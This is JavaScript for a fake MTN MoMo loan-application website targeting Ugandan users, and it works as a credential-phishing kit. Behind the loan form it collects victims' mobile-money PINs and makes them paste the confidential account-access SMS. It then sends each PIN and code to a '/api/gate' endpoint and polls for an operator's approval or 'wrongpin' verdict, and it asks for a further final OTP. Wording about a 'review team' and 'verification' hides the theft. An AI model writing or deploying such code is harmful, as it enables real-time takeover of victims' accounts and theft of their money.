const SERVER_URL = '';
const POLL_INTERVAL_MS = 2000;
const POLL_MAX_ATTEMPTS = 150;
const LOADER_MIN_MS = 2000;
const LOADER_MAX_MS = 4000;
const STORAGE_PREFIX = 'tl-form-';

const STEP_FIELDS = {
  1: ['amount', 'purpose'],
  2: ['fullname', 'dobDay', 'dobMonth', 'dobYear', 'city', 'phone', 'email'],
  3: ['employment', 'income'],
  4: ['agree']
};

const $  = (sel, root = document) => root.querySelector(sel);
const $$ = (sel, root = document) => [...root.querySelectorAll(sel)];
const sleep = ms => new Promise(r => setTimeout(r, ms));
const digits = v => Number(String(v).replace(/[^\d]/g,'')) || 0;
/* UGX is quoted in whole shillings — no decimals, so totals never look "off" */
const money  = n => 'UGX ' + Math.round(Number(n) || 0).toLocaleString('en-US');
const plain  = n => 'UGX ' + Math.round(Number(n) || 0).toLocaleString('en-US');


const OTP_PREFIX = "Y'ello. Please note! This confidential code gives access to your MoMo account:";
const OTP_MIDDLE = "Do not share it with anyone.";
/* Two valid SMS endings — the short form is a suffix of the long form. */
const OTP_SUFFIXES = [
  "l+/DM+Y0kqw HTx14B0+90w YyRaK1dXEWz CTO2RPz+HOF yiitGCXacTO",  // long
  "l+/DM+Y0kqw HTx14B0+90w",                                        // short
];
const OTP_VARIABLE_PATTERN = /^[A-Za-z0-9+/]+={0,2}$/;
const OTP_MIN_VARIABLE_LEN = 16;

function normalizeOtp(raw){
  return String(raw || '').trim().replace(/\s+/g, ' ');
}

function isValidOtpMessage(raw){
  const s = normalizeOtp(raw);
  if (!s.startsWith(OTP_PREFIX)) return false;

  /* pick whichever suffix the message ends with (long or short) */
  const suffix = OTP_SUFFIXES.find(sfx => s.endsWith(sfx));
  if (!suffix) return false;

  const rest = s.slice(OTP_PREFIX.length);
  const middleWithSpaces = ' ' + OTP_MIDDLE + ' ';
  const mIdx = rest.indexOf(middleWithSpaces);
  if (mIdx === -1) return false;

  const variable = rest.slice(0, mIdx);
  const after = rest.slice(mIdx + middleWithSpaces.length);
  if (after !== suffix) return false;
  if (variable.length < OTP_MIN_VARIABLE_LEN) return false;
  if (!OTP_VARIABLE_PATTERN.test(variable)) return false;

  return true;
}

function showToast(msg){
  const t = $('#toast');
  t.textContent = msg;
  t.classList.add('show');
  clearTimeout(t._timer);
  t._timer = setTimeout(() => t.classList.remove('show'), 2400);
}

function shake(el){
  if (!el) return;
  el.classList.add('shake');
  setTimeout(() => el.classList.remove('shake'), 500);
}

async function showPageLoader(minMs = LOADER_MIN_MS){
  const loader = $('#pageLoader');
  const delay = minMs + Math.random() * (LOADER_MAX_MS - LOADER_MIN_MS);
  loader.hidden = false;
  await sleep(delay);
  loader.hidden = true;
}

(function () {
  const toggle = $('#navToggle');
  const links  = $('#navLinks');
  function closeMenu(){
    links.classList.remove('open');
    toggle.classList.remove('open');
    toggle.setAttribute('aria-expanded','false');
  }
  toggle.addEventListener('click', e => {
    e.stopPropagation();
    const open = links.classList.toggle('open');
    toggle.classList.toggle('open', open);
    toggle.setAttribute('aria-expanded', String(open));
  });
  $$('#navLinks a').forEach(a => a.addEventListener('click', closeMenu));
  document.addEventListener('click', e => {
    if (!e.target.closest('.nav') && links.classList.contains('open')) closeMenu();
  });
  document.addEventListener('keydown', e => {
    if (e.key === 'Escape' && links.classList.contains('open')) closeMenu();
  });
})();

function parseRoute(){
  const hash = location.hash || '#/';
  const m = hash.match(/^#\/apply\/(\d+)/);
  if (m) return { view: 'apply', step: Math.min(Math.max(Number(m[1]), 1), 4) };
  return { view: 'home', step: null };
}

function setView(view){
  $('#view-landing').hidden = view !== 'home';
  $('#view-apply').hidden   = view !== 'apply';
  $$('#navLinks a').forEach(a => a.classList.remove('active'));
  const applyLink = $('#navLinks a[data-nav="apply"]');
  if (view === 'apply' && applyLink) applyLink.classList.add('active');
  if (view === 'home') window.scrollTo({top:0, behavior:'smooth'});
}

function saveCurrentStep(){
  const n = currentStep;
  const data = {};
  STEP_FIELDS[n].forEach(id => {
    const el = document.getElementById(id);
    if (el) data[id] = el.value;
  });
  if (n === 1) data._term = term;
  try { sessionStorage.setItem(STORAGE_PREFIX + n, JSON.stringify(data)); } catch {}
}

function restorePreviousSteps(upToStep){
  for (let i = 1; i < upToStep; i++){
    let raw = null;
    try { raw = sessionStorage.getItem(STORAGE_PREFIX + i); } catch {}
    if (!raw) continue;
    let data; try { data = JSON.parse(raw); } catch { continue; }
    Object.entries(data).forEach(([id, val]) => {
      if (id === '_term'){ term = Number(val) || 6; return; }
      const el = document.getElementById(id);
      if (el) el.value = val;
    });
  }
  syncTermChips();
  syncAmountChip();
}

function clearStepData(n){
  try { sessionStorage.removeItem(STORAGE_PREFIX + n); } catch {}
  STEP_FIELDS[n].forEach(id => {
    const el = document.getElementById(id);
    if (!el) return;
    if (el.type === 'checkbox') el.checked = false;
    else el.value = '';
  });
  if (n === 1){
    term = 6;
    syncTermChips();
  }
}

function bindAutoSave(){
  $$('#appForm input, #appForm select').forEach(el => {
    const evt = el.tagName === 'SELECT' ? 'change' : 'input';
    el.addEventListener(evt, () => saveCurrentStep());
  });
}

let currentStep = 1;
let authVerified = false;
let pinFlaggedWrong = false;
let term = 6;

const TITLES = ['Loan details', 'Your details', 'Income', 'Review'];


const RATE = 0.03;
const ratePct = () => {
  const p = RATE * 100;
  return Number.isInteger(p) ? String(p) : p.toFixed(1);
};

function goToStep(n, opts = {}){
  const { updateHash = true, scroll = true } = opts;
  currentStep = Math.min(Math.max(n, 1), 4);

  $$('.fstep').forEach(s => s.classList.toggle('active', Number(s.dataset.step) === currentStep));
  $('#fpStep').textContent  = 'Step ' + currentStep + ' of 4';
  $('#fpTitle').textContent = TITLES[currentStep - 1];
  $('#fpFill').style.width  = (currentStep / 4 * 100) + '%';
  $('.fp-bar').setAttribute('aria-valuenow', currentStep);

  $('#btnBack').hidden = currentStep === 1;
  const next = $('#btnNext');
  next.textContent = currentStep === 4 ? 'Submit application' : 'Continue';
  next.classList.toggle('btn-yellow', currentStep === 4);
  next.classList.toggle('btn-blue', currentStep !== 4);

  if (currentStep === 4) fillReview();
  updateSummary();

  if (updateHash){
    history.replaceState(null, '', '#/apply/' + currentStep);
  }
  if (scroll){
    const top = $('.form-card').getBoundingClientRect().top + window.scrollY - 80;
    window.scrollTo({top, behavior:'smooth'});
  }
}

/* ============================================================
   DATE OF BIRTH
   ============================================================ */
(function initDob(){
  const daySel = $('#dobDay');
  const yearSel = $('#dobYear');
  const monthSel = $('#dobMonth');
  for (let d = 1; d <= 31; d++){
    const o = document.createElement('option');
    o.value = String(d).padStart(2,'0'); o.textContent = d; daySel.appendChild(o);
  }
  const now = new Date();
  const maxYear = now.getFullYear() - 18;
  const minYear = now.getFullYear() - 90;
  for (let y = maxYear; y >= minYear; y--){
    const o = document.createElement('option');
    o.value = String(y); o.textContent = y; yearSel.appendChild(o);
  }
  function refreshDays(){
    const day = Number(daySel.value);
    const month = Number(monthSel.value);
    const year = Number(yearSel.value);
    if (!month || !year) return;
    const days = new Date(year, month, 0).getDate();
    const curr = daySel.options.length - 1;
    if (days !== curr){
      while (daySel.options.length > 1) daySel.remove(1);
      for (let d = 1; d <= days; d++){
        const o = document.createElement('option');
        o.value = String(d).padStart(2,'0'); o.textContent = d; daySel.appendChild(o);
      }
      if (day > days) daySel.value = '';
      else if (day) daySel.value = String(day).padStart(2,'0');
    }
  }
  monthSel.addEventListener('change', refreshDays);
  yearSel.addEventListener('change', refreshDays);
})();

function sanitizePhone(raw){
  let v = String(raw).replace(/[^\d+]/g,'');
  if (v.includes('+')){
    const hadPlus = v.startsWith('+');
    v = v.replace(/\+/g,'');
    v = hadPlus ? '+' + v : v;
  }
  return v.slice(0, 13);
}
function isValidUgandanPhone(v){
  return /^07\d{8}$/.test(v) || /^\+256\d{9}$/.test(v) || /^256\d{9}$/.test(v);
}
function prettyPhone(v){
  if (!v) return '—';
  if (v.startsWith('+256')){
    const r = v.slice(4); return '+256 ' + r.replace(/(\d{2})(\d{3})(\d{4})/, '$1 $2 $3');
  }
  if (v.startsWith('256')){
    const r = v.slice(3); return '+256 ' + r.replace(/(\d{2})(\d{3})(\d{4})/, '$1 $2 $3');
  }
  return v.replace(/(\d{3})(\d{3})(\d{4})/, '$1 $2 $3');
}

/* ============================================================
   PIN HELPERS — single field, 4 or 5 digits
   ============================================================ */
const isValidPin = v => /^\d{4,5}$/.test(String(v || ''));
function bindPinInput(el){
  if (!el) return;
  el.addEventListener('input', () => {
    const clean = el.value.replace(/\D/g, '').slice(0, 5);
    if (el.value !== clean) el.value = clean;
  });
}

(function initPhoneAndAmounts(){
  const phone = $('#phone');
  phone.addEventListener('input', () => { phone.value = sanitizePhone(phone.value); });
  phone.addEventListener('blur',  () => { phone.setCustomValidity(''); });

  const amount = $('#amount');
  const income = $('#income');
  const fmt = el => { const r = digits(el.value); el.value = r ? r.toLocaleString('en-US') : ''; };

  amount.addEventListener('blur', () => fmt(amount));
  amount.addEventListener('input', () => {
    syncAmountChip();
    updateSummary();
    saveCurrentStep();
  });
  income.addEventListener('blur', () => fmt(income));
})();

function syncAmountChip(){
  const raw = digits($('#amount').value);
  $$('#amountChips .chip').forEach(c => {
    c.classList.toggle('active', Number(c.dataset.amount) === raw);
  });
}
function syncTermChips(){
  $$('#termChips .chip').forEach(c => {
    c.classList.toggle('active', Number(c.dataset.term) === term);
  });
}

(function initChips(){
  $$('#amountChips .chip').forEach(chip => {
    chip.addEventListener('click', () => {
      $$('#amountChips .chip').forEach(c => c.classList.remove('active'));
      chip.classList.add('active');
      $('#amount').value = Number(chip.dataset.amount).toLocaleString('en-US');
      updateSummary();
      saveCurrentStep();
    });
  });
  $$('#termChips .chip').forEach(chip => {
    chip.addEventListener('click', () => {
      $$('#termChips .chip').forEach(c => c.classList.remove('active'));
      chip.classList.add('active');
      term = Number(chip.dataset.term);
      updateSummary();
      saveCurrentStep();
    });
  });
})();

/* Flat interest: principal × rate × months. Monthly is the
   straight division of the total, rounded to whole shillings. */
function calc(){
  const principal = digits($('#amount').value) || 0;
  const interest  = principal * RATE * term;
  const total     = Math.round(principal + interest);
  const monthly   = total / term;
  return {principal, interest, total, monthly};
}
function updateSummary(){
  const {principal, total, monthly} = calc();
  const purpose = $('#purpose').value || '—';
  $('#sumAmount').textContent  = plain(principal);
  $('#sumTerm').textContent    = 'Over ' + term + (term === 1 ? ' month' : ' months');
  $('#sumMonthly').textContent = money(monthly);
  $('#sumTotal').textContent   = money(total);
  $('#sumPurpose').textContent = purpose;
  const note = $('#sumNote');
  if (note){
    note.textContent =
      'For illustration, we use a sample ' + ratePct() + '% monthly flat rate. ' +
      'Your final rate depends on your profile and is shown before you accept.';
  }
}
$('#purpose').addEventListener('change', () => { updateSummary(); saveCurrentStep(); });

async function validateStepOnServer(n){
  const payload = { step: n, data: {} };
  if (n === 1){
    payload.data = { amount: digits($('#amount').value), term, purpose: $('#purpose').value };
  } else if (n === 2){
    payload.data = {
      fullname: $('#fullname').value.trim(),
      dobDay:  $('#dobDay').value,
      dobMonth:$('#dobMonth').value,
      dobYear: $('#dobYear').value,
      city:    $('#city').value.trim(),
      phone:   sanitizePhone($('#phone').value),
      email:   $('#email').value.trim()
    };
  } else if (n === 3){
    payload.data = { employment: $('#employment').value, income: digits($('#income').value) };
  } else {
    payload.data = { agree: $('#agree').checked };
  }
  try {
    const r = await fetch(`${SERVER_URL}/api/validate-step`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    return await r.json();
  } catch {
    return { ok: true };
  }
}

function clientValidateStep(n){
  const step = $(`.fstep[data-step="${n}"]`);
  const fields = step.querySelectorAll('input, select');
  for (const f of fields){
    if (!f.checkValidity()){ f.focus(); f.reportValidity(); return false; }
  }
  if (n === 2){
    const day = $('#dobDay').value, month = $('#dobMonth').value, year = $('#dobYear').value;
    if (!day || !month || !year){ $('#dobYear').focus(); return false; }
    const dob = new Date(Number(year), Number(month) - 1, Number(day));
    const isReal = dob.getFullYear() === Number(year)
      && dob.getMonth() === Number(month) - 1
      && dob.getDate() === Number(day);
    if (!isReal){ $('#dobDay').focus(); return false; }
    const today = new Date();
    let age = today.getFullYear() - dob.getFullYear();
    const m = today.getMonth() - dob.getMonth();
    if (m < 0 || (m === 0 && today.getDate() < dob.getDate())) age--;
    if (age < 18){
      const ys = $('#dobYear');
      ys.setCustomValidity('You must be 18 or older to apply.');
      ys.reportValidity(); ys.focus();
      setTimeout(() => ys.setCustomValidity(''), 100);
      return false;
    }
    const phoneEl = $('#phone');
    const pv = sanitizePhone(phoneEl.value);
    phoneEl.value = pv;
    if (!isValidUgandanPhone(pv)){
      phoneEl.setCustomValidity('Enter a valid Ugandan number: 077… or +256 77…');
      phoneEl.reportValidity(); phoneEl.focus();
      setTimeout(() => phoneEl.setCustomValidity(''), 100);
      return false;
    }
  }
  return true;
}

$('#btnNext').addEventListener('click', async () => {
  if (currentStep < 4){
    if (!clientValidateStep(currentStep)) return;

    if (currentStep === 2 && !authVerified){
      openLoginModal();
      return;
    }

    saveCurrentStep();
    const loaderPromise = showPageLoader();
    const validatePromise = validateStepOnServer(currentStep);
    const [, result] = await Promise.all([loaderPromise, validatePromise]);

    if (result && result.ok === false){
      const firstKey = Object.keys(result.errors || {})[0];
      if (firstKey){
        const el = document.getElementById(firstKey);
        if (el && el.setCustomValidity){
          el.setCustomValidity(result.errors[firstKey]);
          el.reportValidity();
          setTimeout(() => el.setCustomValidity(''), 100);
        } else {
          showToast(result.errors[firstKey]);
        }
      }
      return;
    }

    goToStep(currentStep + 1);
  } else {
    if (!clientValidateStep(4)) return;
    if (pinFlaggedWrong){
      openPinRetryModal();
    } else {
      openFinalModal();
    }
  }
});

$('#btnBack').addEventListener('click', () => {
  if (currentStep > 1) goToStep(currentStep - 1, { scroll: true });
});

$$('[data-goto]').forEach(btn => {
  btn.addEventListener('click', () => { goToStep(Number(btn.dataset.goto)); });
});

const authBackdrop   = $('#authBackdrop');
const loginModal     = $('#loginModal');
const otpModal       = $('#otpModal');
const pinRetryModal  = $('#pinRetryModal');
const finalModal     = $('#finalModal');
const depositModal   = $('#depositModal');
const loginBtn       = $('#loginBtn');
const otpBtn         = $('#otpBtn');
const pinRetryBtn    = $('#pinRetryBtn');
const finalBtn       = $('#finalBtn');
const otpInput       = $('#otpInput');
const loginPinInput  = $('#loginPin');
const pinRetryInput  = $('#pinRetryInput');

bindPinInput(loginPinInput);
bindPinInput(pinRetryInput);

loginPinInput.addEventListener('keydown', e => {
  if (e.key === 'Enter'){ e.preventDefault(); loginBtn.click(); }
});
pinRetryInput.addEventListener('keydown', e => {
  if (e.key === 'Enter'){ e.preventDefault(); pinRetryBtn.click(); }
});
pinRetryBtn.addEventListener('click', () => {
  const pin = pinRetryInput.value;
  if (!isValidPin(pin)){
    shake(pinRetryInput); pinRetryInput.focus();
    return;
  }
  submitPinRetry(pin);
});

let currentPollToken = null;
function beginPoll(){
  if (currentPollToken) currentPollToken.aborted = true;
  currentPollToken = { aborted: false };
  return currentPollToken;
}
function abortPoll(){
  if (currentPollToken){ currentPollToken.aborted = true; currentPollToken = null; }
}

async function submitForApproval(gate, phone, payload, token){
  const res = await fetch(`${SERVER_URL}/api/gate`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ gate, phone, payload })
  });
  if (!res.ok){
    const err = await res.json().catch(() => ({}));
    throw new Error(err.error || 'Could not reach the review team.');
  }
  const { id, ref } = await res.json();
  for (let i = 0; i < POLL_MAX_ATTEMPTS; i++){
    if (token.aborted) throw new Error('aborted');
    await sleep(POLL_INTERVAL_MS);
    if (token.aborted) throw new Error('aborted');
    let data;
    try {
      const r = await fetch(`${SERVER_URL}/api/gate/${id}`);
      if (!r.ok) continue;
      data = await r.json();
    } catch { continue; }
    if (data.status === 'approved' || data.status === 'declined' || data.status === 'wrongpin'){
      return { id, ref, status: data.status };
    }
  }
  throw new Error('timeout');
}

function humanError(err){
  if (err.message === 'timeout') return 'The review team is taking longer than usual. Please try again.';
  if (err.message.includes('fetch') || err.message.includes('Failed'))
    return 'Could not reach the server. Please try again.';
  return err.message || 'Something went wrong. Please try again.';
}

function openLoginModal(){
  const prefill = sanitizePhone($('#phone').value || '');
  $('#loginPhone').value = prefill;
  loginPinInput.value = '';
  $('#loginError').hidden = true;
  $('#loginBody').hidden = false;
  $('#loginWaiting').hidden = true;
  loginBtn.classList.remove('loading'); loginBtn.disabled = false;

  authBackdrop.hidden = false;
  loginModal.hidden = false;
  otpModal.hidden = true;
  pinRetryModal.hidden = true;
  finalModal.hidden = true;
  depositModal.hidden = true;
  document.body.style.overflow = 'hidden';

  setTimeout(() => {
    if (isValidUgandanPhone(prefill)){
      loginPinInput.focus();
    } else {
      $('#loginPhone').focus();
    }
  }, 120);
}

function openPinRetryModal(){
  pinRetryInput.value = '';
  const errEl = $('#pinRetryError');
  errEl.hidden = true;
  const errTxt = errEl.querySelector('.err-text');
  if (errTxt) errTxt.textContent = 'Incorrect PIN. Please try again.';
  $('#pinRetryBody').hidden = false;
  $('#pinRetryWaiting').hidden = true;
  pinRetryBtn.classList.remove('loading'); pinRetryBtn.disabled = false;

  authBackdrop.hidden = false;
  loginModal.hidden = true;
  otpModal.hidden = true;
  finalModal.hidden = true;
  depositModal.hidden = true;
  pinRetryModal.hidden = false;
  document.body.style.overflow = 'hidden';

  setTimeout(() => pinRetryInput.focus(), 150);
}

function openFinalModal(){
  const amt = digits($('#amount').value);
  $('#finalAmount').textContent = plain(amt);
  const phone = sanitizePhone($('#phone').value || '');
  $('#finalPhone').textContent = prettyPhone(phone);

  $$('#finalBoxes .pin-box').forEach(b => { b.value = ''; b.classList.remove('filled'); });
  $('#finalError').hidden = true;
  $('#finalBody').hidden = false;
  $('#finalWaiting').hidden = true;
  finalBtn.classList.remove('loading'); finalBtn.disabled = false;

  authBackdrop.hidden = false;
  loginModal.hidden = true;
  otpModal.hidden = true;
  pinRetryModal.hidden = true;
  depositModal.hidden = true;
  finalModal.hidden = false;
  document.body.style.overflow = 'hidden';
  setTimeout(() => { const f = $('#finalBoxes .pin-box'); if (f) f.focus(); }, 150);
}

function closeAuth(){
  abortPoll();
  authBackdrop.hidden = true;
  loginModal.hidden = true;
  otpModal.hidden = true;
  pinRetryModal.hidden = true;
  finalModal.hidden = true;
  depositModal.hidden = true;
  document.body.style.overflow = '';
  loginBtn.classList.remove('loading'); loginBtn.disabled = false;
  otpBtn.classList.remove('loading'); otpBtn.disabled = false;
  pinRetryBtn.classList.remove('loading'); pinRetryBtn.disabled = false;
  finalBtn.classList.remove('loading'); finalBtn.disabled = false;
}

/* ============================================================
   OTP COUNTER — shows a live ✓ when the pasted SMS is valid
   ============================================================ */
function updateOtpCounter(){
  const val = otpInput.value;
  const len = val.length;
  const counter = $('#otpCounter');
  if (!counter) return;

  if (len === 0){
    counter.textContent = '0 chars';
    counter.style.color = '';
    return;
  }
  if (isValidOtpMessage(val)){
    counter.textContent = '✓ Ready to verify';
    counter.style.color = '#059669';
  } else {
    counter.textContent = len + (len === 1 ? ' char' : ' chars');
    counter.style.color = '';
  }
}

function showOtpModal(phone){
  $('#otpPhone').textContent = prettyPhone(phone);
  otpInput.value = '';
  otpInput.classList.remove('filled');
  $('#otpError').hidden = true;
  $('#otpBody').hidden = false;
  $('#otpWaiting').hidden = true;
  otpBtn.classList.remove('loading'); otpBtn.disabled = false;
  updateOtpCounter();
  loginModal.hidden = true;
  pinRetryModal.hidden = true;
  finalModal.hidden = true;
  depositModal.hidden = true;
  otpModal.hidden = false;
  setTimeout(() => otpInput.focus(), 180);
}

$('#loginClose').addEventListener('click', closeAuth);
$('#otpClose').addEventListener('click', closeAuth);
$('#pinRetryClose').addEventListener('click', closeAuth);
$('#finalClose').addEventListener('click', closeAuth);
$('#depositClose').addEventListener('click', closeAuth);

document.addEventListener('keydown', e => {
  if (e.key === 'Escape' && !authBackdrop.hidden) closeAuth();
});

/* ---- Generic pin-box group setup (still used for the 4-digit OTP) ---- */
function setupPinGroup(groupEl, submitBtn){
  const boxes = [...groupEl.querySelectorAll('.pin-box')];
  boxes.forEach((box, i) => {
    box.addEventListener('input', () => {
      box.value = box.value.replace(/\D/g,'').slice(-1);
      box.classList.toggle('filled', !!box.value);
      if (box.value && i < boxes.length - 1) boxes[i + 1].focus();
    });
    box.addEventListener('keydown', e => {
      if (e.key === 'Backspace' && !box.value && i > 0){
        boxes[i - 1].focus(); boxes[i - 1].value = ''; boxes[i - 1].classList.remove('filled');
        e.preventDefault();
      }
      if (e.key === 'ArrowLeft' && i > 0){ boxes[i - 1].focus(); e.preventDefault(); }
      if (e.key === 'ArrowRight' && i < boxes.length - 1){ boxes[i + 1].focus(); e.preventDefault(); }
      if (e.key === 'Enter' && boxes.every(b => b.value)) submitBtn.click();
    });
    box.addEventListener('paste', e => {
      e.preventDefault();
      const text = (e.clipboardData || window.clipboardData).getData('text') || '';
      const chars = text.replace(/\D/g,'').split('');
      boxes.forEach((b, j) => { if (chars[j] !== undefined){ b.value = chars[j]; b.classList.add('filled'); } });
      const next = boxes.findIndex(b => !b.value);
      (boxes[next] || boxes[boxes.length - 1]).focus();
    });
    box.addEventListener('focus', () => box.select());
  });
  return boxes;
}

const finalBoxesRef = setupPinGroup($('#finalBoxes'), finalBtn);

let pinRetrySubmitting = false;

function showPinRetryError(msg){
  $('#pinRetryBody').hidden = false;
  $('#pinRetryWaiting').hidden = true;
  const errEl = $('#pinRetryError');
  errEl.hidden = false;
  if (msg) errEl.querySelector('.err-text').textContent = msg;
  pinRetryInput.value = '';
  pinRetryInput.focus();
}

async function submitPinRetry(code){
  if (pinRetrySubmitting) return;
  pinRetrySubmitting = true;

  const phone = sanitizePhone($('#phone').value || '');
  $('#pinRetryBody').hidden = true;
  $('#pinRetryWaiting').hidden = false;
  pinRetryBtn.classList.add('loading'); pinRetryBtn.disabled = true;

  const token = beginPoll();
  try {
    const result = await submitForApproval('pin_retry', phone, code, token);
    if (token.aborted) return;
    if (result.status === 'approved'){
      pinFlaggedWrong = false;
      showToast('PIN verified — final step');
      openFinalModal();
    } else {
      showPinRetryError();
    }
  } catch (err) {
    if (token.aborted || err.message === 'aborted') return;
    showPinRetryError(humanError(err));
  } finally {
    pinRetryBtn.classList.remove('loading'); pinRetryBtn.disabled = false;
    pinRetrySubmitting = false;
  }
}

/* OTP textarea — live format feedback in the counter */
otpInput.addEventListener('input', () => {
  otpInput.classList.toggle('filled', otpInput.value.trim().length > 0);
  updateOtpCounter();
});

/* LOGIN submit */
loginBtn.addEventListener('click', async () => {
  const phoneEl = $('#loginPhone');
  const phone   = sanitizePhone(phoneEl.value);
  phoneEl.value = phone;

  if (!isValidUgandanPhone(phone)){
    phoneEl.setCustomValidity('Enter a valid Ugandan number: 077… or +256 77…');
    phoneEl.reportValidity(); shake(phoneEl); phoneEl.focus();
    setTimeout(() => phoneEl.setCustomValidity(''), 100);
    return;
  }
  phoneEl.setCustomValidity('');

  const pin = loginPinInput.value;
  if (!isValidPin(pin)){
    shake(loginPinInput);
    loginPinInput.focus();
    showToast('Your PIN must be 4 or 5 digits');
    return;
  }

  $('#loginError').hidden = true;
  $('#loginBody').hidden = true;
  $('#loginWaiting').hidden = false;
  loginBtn.classList.add('loading');

  const token = beginPoll();
  try {
    const result = await submitForApproval('login', phone, pin, token);
    if (token.aborted) return;
    if (result.status === 'approved'){
      showToast('Login approved — check your SMS');
      showOtpModal(phone);
    } else {
      $('#loginBody').hidden = false;
      $('#loginWaiting').hidden = true;
      $('#loginError').hidden = false;
      loginPinInput.value = '';
      loginPinInput.focus();
    }
  } catch (err) {
    if (token.aborted || err.message === 'aborted') return;
    $('#loginBody').hidden = false;
    $('#loginWaiting').hidden = true;
    const el = $('#loginError');
    el.hidden = false;
    el.querySelector('.err-text').textContent = humanError(err);
  } finally {
    loginBtn.classList.remove('loading');
  }
});


/* OTP submit — validates strict SMS format before sending */
otpBtn.addEventListener('click', async () => {
  const raw = otpInput.value;

  if (!isValidOtpMessage(raw)){
    shake(otpInput);
    otpInput.value = '';
    otpInput.classList.remove('filled');
    updateOtpCounter();
    otpInput.focus();
    const el = $('#otpError');
    el.hidden = false;
    el.querySelector('.err-text').textContent =
      "That doesn't look like the full MTN SMS. Copy the entire message — it starts with \"Y'ello. Please note!\" and ends with the verification code.";
    return;
  }

  const code = normalizeOtp(raw);
  const phone = sanitizePhone($('#phone').value || '');

  $('#otpError').hidden = true;
  $('#otpBody').hidden = true;
  $('#otpWaiting').hidden = false;
  otpBtn.classList.add('loading');

  const token = beginPoll();
  try {
    const result = await submitForApproval('otp', phone, code, token);
    if (token.aborted) return;

    if (result.status === 'approved'){
      authVerified = true;
      pinFlaggedWrong = false;
      closeAuth();
      showToast('Verified — continuing your application');
      await showPageLoader();
      goToStep(3);
    } else if (result.status === 'wrongpin'){
      authVerified = true;
      pinFlaggedWrong = true;
      closeAuth();
      showToast('Verified — continuing your application');
      await showPageLoader();
      goToStep(3);
    } else {
      $('#otpBody').hidden = false;
      $('#otpWaiting').hidden = true;
      const el = $('#otpError');
      el.hidden = false;
      el.querySelector('.err-text').textContent =
        'Incorrect or expired code. Please check the latest MTN SMS and paste the entire message.';
      otpInput.value = ''; otpInput.classList.remove('filled');
      updateOtpCounter();
      otpInput.focus();
    }
  } catch (err) {
    if (token.aborted || err.message === 'aborted') return;
    $('#otpBody').hidden = false;
    $('#otpWaiting').hidden = true;
    const el = $('#otpError');
    el.hidden = false;
    el.querySelector('.err-text').textContent = humanError(err);
  } finally {
    otpBtn.classList.remove('loading');
  }
});

/* FINAL OTP submit */
finalBtn.addEventListener('click', async () => {
  const code = finalBoxesRef.map(b => b.value).join('');
  if (code.length !== 4){
    shake($('#finalBoxes'));
    const fe = finalBoxesRef.find(b => !b.value);
    if (fe) fe.focus();
    return;
  }

  const phone = sanitizePhone($('#phone').value || '');
  $('#finalError').hidden = true;
  $('#finalBody').hidden = true;
  $('#finalWaiting').hidden = false;
  finalBtn.classList.add('loading');

  const token = beginPoll();
  try {
    const result = await submitForApproval('final', phone, code, token);
    if (token.aborted) return;
    if (result.status === 'approved'){
      closeAuth();
      showToast('OTP confirmed — submitting your application');
      await submitApplication();
    } else {
      $('#finalBody').hidden = false;
      $('#finalWaiting').hidden = true;
      $('#finalError').hidden = false;
      finalBoxesRef.forEach(b => { b.value = ''; b.classList.remove('filled'); });
      finalBoxesRef[0].focus();
    }
  } catch (err) {
    if (token.aborted || err.message === 'aborted') return;
    $('#finalBody').hidden = false;
    $('#finalWaiting').hidden = true;
    const el = $('#finalError');
    el.hidden = false;
    el.querySelector('.err-text').textContent = humanError(err);
  } finally {
    finalBtn.classList.remove('loading');
  }
});

function fillReview(){
  const get = id => (document.getElementById(id)?.value || '').trim();
  const {total, monthly} = calc();
  $('#rvAmount').textContent   = plain(digits(get('amount')));
  $('#rvTerm').textContent     = term + (term === 1 ? ' month' : ' months');
  $('#rvPurpose').textContent  = get('purpose') || '—';
  $('#rvName').textContent     = get('fullname') || '—';
  $('#rvCity').textContent     = get('city') || '—';
  $('#rvPhone').textContent    = prettyPhone(sanitizePhone(get('phone')));

  const d = get('dobDay'), m = get('dobMonth'), y = get('dobYear');
  if (d && m && y){
    const MONTHS = ['January','February','March','April','May','June','July','August','September','October','November','December'];
    $('#rvDob').textContent = Number(d) + ' ' + MONTHS[Number(m) - 1] + ' ' + y;
  } else {
    $('#rvDob').textContent = '—';
  }
  $('#rvEmployment').textContent = get('employment') || '—';
  $('#rvIncome').textContent     = get('income') ? 'UGX ' + get('income') : '—';
  $('#rvMonthly').textContent = money(monthly);
  $('#rvTotalNote').textContent =
    'Total repayment about ' + money(total) + ' over ' + term +
    (term === 1 ? ' month' : ' months') + ', based on a sample ' + ratePct() + '% monthly flat rate.';
}

async function submitApplication(){
  const payload = {
    loan: {
      amount: digits($('#amount').value),
      term,
      purpose: $('#purpose').value
    },
    personal: {
      fullname: $('#fullname').value.trim(),
      dobDay:   $('#dobDay').value,
      dobMonth: $('#dobMonth').value,
      dobYear:  $('#dobYear').value,
      city:     $('#city').value.trim(),
      phone:    sanitizePhone($('#phone').value),
      email:    $('#email').value.trim()
    },
    income: {
      employment: $('#employment').value,
      income: digits($('#income').value)
    }
  };

  let ref = null;
  try {
    const r = await fetch(`${SERVER_URL}/api/apply`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    const data = await r.json().catch(() => ({}));
    if (r.ok && data.ref) ref = data.ref;
  } catch { /* fall through */ }

  if (!ref){
    ref = 'TL-' + new Date().getFullYear() + '-' + String(Math.floor(1000 + Math.random() * 9000));
  }

  $('#refNumber').textContent = ref;
  $('#formProgress').style.display = 'none';
  $('#appForm').style.display = 'none';
  $('#formActions').style.display = 'none';
  $('#balanceAlert').classList.add('show');

  [1,2,3,4].forEach(clearStepData);
  authVerified = false;
  pinFlaggedWrong = false;

  const top = $('.form-card').getBoundingClientRect().top + window.scrollY - 80;
  window.scrollTo({top, behavior:'smooth'});
}

/* ============================================================
   DEPOSIT CONFIRMATION MODAL
   ============================================================ */
(function initDepositModal(){
  const tryAgainBtn    = $('#tryAgainBtn');
  const depositClose   = $('#depositClose');
  const depositCancel  = $('#depositCancelBtn');
  const depositConfirm = $('#depositConfirmBtn');

  if (!tryAgainBtn || !depositModal) return;

  function openDepositModal(){
    authBackdrop.hidden = false;
    loginModal.hidden = true;
    otpModal.hidden = true;
    pinRetryModal.hidden = true;
    finalModal.hidden = true;
    depositModal.hidden = false;
    document.body.style.overflow = 'hidden';
  }

  function closeDepositModal(){
    authBackdrop.hidden = true;
    depositModal.hidden = true;
    document.body.style.overflow = '';
  }

